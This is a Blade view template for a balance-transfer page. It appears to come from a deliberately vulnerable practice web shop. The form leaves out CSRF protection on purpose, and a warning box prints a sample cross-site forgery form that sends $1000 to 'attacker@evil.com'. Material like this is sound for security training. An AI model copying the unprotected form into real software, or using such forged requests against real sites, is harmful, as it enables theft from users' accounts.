@extends('layouts.app')
@section('title', 'Transfer')

@section('content')
<div class="container py-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h1 style="font-size: 28px; font-weight: 700;">💸 Transfer Balance</h1>
            <p class="text-muted mb-4">Send money to another user</p>

            <div class="card border-0 shadow-sm" style="border-radius: 16px;">
                <div class="card-body p-4">
                    <div class="mb-4 p-3" style="background: var(--vs-bg-soft); border-radius: 8px;">
                        <small class="text-muted">Your Balance</small>
                        <div style="font-size: 28px; font-weight: 700; color: var(--vs-accent);">
                            ${{ number_format($user->balance ?? 0, 2) }}
                        </div>
                    </div>

                    <!-- NO CSRF token in this form! -->
                    <form method="POST" action="/transfer">
                        <div class="mb-3">
                            <label class="form-label fw-medium">Recipient Email</label>
                            <input type="email" name="to" class="form-control" style="border-radius: 8px; padding: 10px 14px;" placeholder="alice@vulnshop.test" required>
                        </div>
                        <div class="mb-3">
                            <label class="form-label fw-medium">Amount ($)</label>
                            <input type="number" name="amount" class="form-control" style="border-radius: 8px; padding: 10px 14px;" step="0.01" min="0.01" required>
                        </div>
                        <button type="submit" class="btn btn-vs-primary w-100">Transfer</button>
                    </form>
                </div>
            </div>

            <div class="mt-3 p-3" style="background: #fef2f2; border-radius: 8px; font-size: 13px;">
                <strong>⚠️ CSRF Disabled:</strong> This form has no CSRF token. Create an external HTML page with:
                <pre class="mt-2 mb-0" style="font-size: 12px;">&lt;form action="http://localhost:8000/transfer" method="POST"&gt;
  &lt;input name="to" value="attacker@evil.com"&gt;
  &lt;input name="amount" value="1000"&gt;
  &lt;input type="submit"&gt;
&lt;/form&gt;</pre>
            </div>
        </div>
    </div>
</div>
@endsection
